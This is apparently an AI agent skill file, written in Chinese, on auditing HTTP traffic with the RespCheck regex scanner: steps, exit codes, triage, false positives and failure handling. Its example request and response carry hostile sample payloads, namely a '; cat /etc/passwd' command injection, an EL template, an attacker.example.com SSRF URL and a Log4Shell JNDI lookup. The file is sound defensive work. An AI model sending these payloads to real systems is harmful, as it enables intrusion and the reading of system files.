---
name: respcheck
description: |
  用 RespCheck 的规则集审计 HTTP 请求/响应报文，找出可利用的安全问题，输出结构化命中结果。
  当用户说"审计这份 HTTP 报文"、"检测响应里有没有漏洞"、"这个请求有没有被注入"、
  "这个抓包有没有问题"、或直接丢来一份 HTTP 流量（curl 输出、代理抓包、.http 文件）
  要做安全审查时，用这个 skill。不用于：主动利用或生成 payload、源码扫描（SAST）、
  只想要漏洞原理科普、或者跟 HTTP 报文无关的安全问题。
---

# RespCheck

用正则规则集审计 HTTP 报文,命中的是**可利用形态**,不是"端点存在"。RespCheck 本身只做文本匹配:不发请求、不碰目标,输入就是报文原文。

## 步骤

1. **收报文**。要请求报文(请求行+头+空行+体)和/或响应报文(状态行+头+空行+体);只给 URL 就先抓一份,`curl.exe -i` 的输出正好是工具要的报文格式。
   两边都给最好:请求侧命中通常是攻击尝试,响应侧命中更说明服务端已有可利用弱点,只给一边就只扫得到一边。
   只做报文分析,不做利用;用户要求"去利用它"时,那不是这个 skill 的事。
2. **落成 UTF-8 文本文件**,头体之间必须有空行(工具按第一个空行切分)。用 write 工具写,别用 `Set-Content`(5.1 会写 GBK 或 BOM)。
3. **跑 CLI**,命令里写 jar 的**绝对路径**(相对路径在脚本里一 `cd` 就失效,报 `Unable to access jarfile`):
   ```powershell
   java -jar "<jar 绝对路径>" --request req.txt --response resp.txt
   ```
   jar 是 RespCheck 仓库构建出来的 `target\respcheck-cli.jar`。**找不到 jar 就停下来问用户**,禁止私自下载或编译。
   只给响应就换成 `--response resp.txt`;只有响应时别去请求目标。报文在 stdin 就用 `--request-stdin`/`--response-stdin`。
4. **先看 `errors` 再看 `findings`**。`errors` 非空 = 有规则没加载成功,覆盖面不全;**`findings` 里的命中依然是有效命中,别因为有 errors 就丢掉,也不能反过来当成"扫干净了"**。
   退出码:`0` 干净、`1` 有命中、`2` 用法错误或输入读不到、`3` 规则集有错(结果不完整)。`3` 优先于 `1`——结论不完整比有没有命中更需要先说。
5. **逐条分诊**。看 `match` 落在哪一段(`request.headers`/`request.body`/`response.headers`/`response.body`)、前后是什么:
   - 命中的是**利用形态**(命令替换符、目录穿越、SpEL 模板、gadget 类名、凭据原文),不是"端点存在"。Kibana Dev Tools、调改密接口、访问 Actuator 这类运维动作本就不该命中。
   - `tags` 里 `cve:`/`cwe:` 用来聚合,同一个 CVE 常有两条规则(版本指纹/利用载荷),按 tag 合并成一条。
   - 同一条规则请求侧和响应侧都命中:重点看,通常说明请求已被服务端处理。
   - 段级 `excludes` 命中 WAF/honeypot 标记时会抑制该规则,所以拦截页不会让这条规则误报。
6. **汇报**。输出已按严重级降序,按这个顺序列,每条给:规则 ID、命中位置、命中片段(原样引用)、风险与排查方向(取 `description`)、CVE/CWE、**一条可执行的验证动作**。
   "命中"和"可利用"是两件事,验证动作要具体到"看什么、怎么确认":差「建议进一步排查该漏洞」,好「确认响应 `Set-Cookie` 是否带 `HttpOnly`」。

## 汇报时必须交代

- 规则 ID、命中位置(`targets`)、命中片段(`match`)、风险说明(`description`)、CVE/CWE(`tags`)、一条验证动作
- `errors` 是否为空、退出码是多少
- 哪些是工具判定、哪些是你的推断,分开说
- 没命中时说"**未命中已知规则**",不是"目标安全"
- 拿不准能不能利用就写"疑似,需要 X 确认",别写"存在 XX 漏洞"

工具**不输出严重级标签**:库不把 `severity` 放进 finding,CLI 也不回查规则集,严重级只体现在排序上。要写严重级就按规则 ID 去规则定义文件(`src/main/resources/rules/` 下的 YAML)查那一条,只查要写进报告的几条,查不到写"未标注",不要自己编。想知道工具覆盖哪些规则,读规则定义文件即可,不必预先把规则清单读进上下文。

## 常见误报

版本指纹(功能可能没开、已打补丁——要确认版本和相关功能是否启用)、凭据泄露(测试环境假密钥、文档占位符——得看上下文)、错误信息(正常业务异常也会中——看异常是否业务可控)、默认密钥(中间件未必部署着——要确认目标确实跑着它)、管理端点暴露(暴露≠未授权——看响应内容和状态码)、请求侧载荷(对方自己做的渗透测试流量——结合上下文判断)。
段级 `excludes` 只挡 WAF/honeypot 标记,"示例值"这类得人工看上下文。

## 工具覆盖不到

业务逻辑漏洞(越权、支付篡改、验证码绕过、竞态)、没有特征串的鉴权绕过、注入点存在但当前没被利用、加密/编码后的载荷(base64、rot13、自定义编码)、分块传输或流式响应里被拆散的载荷。
遇到就在汇报里写"本次自动扫描未覆盖该类风险"。

## 失败处理

| 情况 | 怎么办 |
|---|---|
| jar 找不到 | **问用户确认** jar 路径,或请用户自己构建(`mvn -o -q package`)。**不要私自下载,也不要私自编译** |
| `java` 找不到 | 需要 JDK 8+,告诉用户;不要换别的扫描器顶替,结论不可比 |
| 退出码 2 | 用法错误或输入读不到,跑 `--help` 看用法 |
| 退出码 3 | 有规则没加载成功,`errors` 里有 `stage`/`source`/`ruleId`/`message`,说清受影响规则并声明结论不完整(**已有命中照常报**) |
| 报文非 UTF-8 | 转 UTF-8 再扫,否则中文部分匹配不上,静默漏掉 |
| body 是 gzip | CLI 会自动解压(整份或只解压 body),`notes` 会写明 |
| body 是 base64 | 工具不解码,先解开再扫 |
| chunked 编码 | 不解码,载荷通常仍能命中,但长度头会混进正文,片段可能带噪声 |

## 例:用户同时贴了请求和响应

> 请求:`POST /api/report HTTP/1.1` + `Host: shop.example.com` + `{"url":"http://attacker.example.com/x","cmd":"; cat /etc/passwd","tpl":"${7*7}"}`
> 响应:`HTTP/1.1 200 OK` + `{"msg":"${jndi:ldap://attacker.example.com/a}"}`

```powershell
java -jar "<jar 绝对路径>" --request req.txt --response resp.txt
```
→ 退出码 1,三处命中:请求侧 `RC-GENERIC-CMD-INJECTION`、`RC-GENERIC-EL-INJECTION`,响应侧 `RC-JVM-LOG4J-JNDI`(`cve:CVE-2021-44228`)。
**请求侧和响应侧分开定性**:前者说明有人在试着利用,后者说明服务端已有可利用弱点,不能合并成一条。

## Windows 注意事项

- `curl` 在 PowerShell 5.1 里是 `Invoke-WebRequest` 的别名,**用 `curl.exe`**
- 路径有空格时给参数加引号:`--response "<含空格>\resp.txt"`
- CLI 的 stdout 固定 UTF-8,中文规则描述不会乱码

## 工具源码在哪

https://github.com/InterTraveler/RespCheck
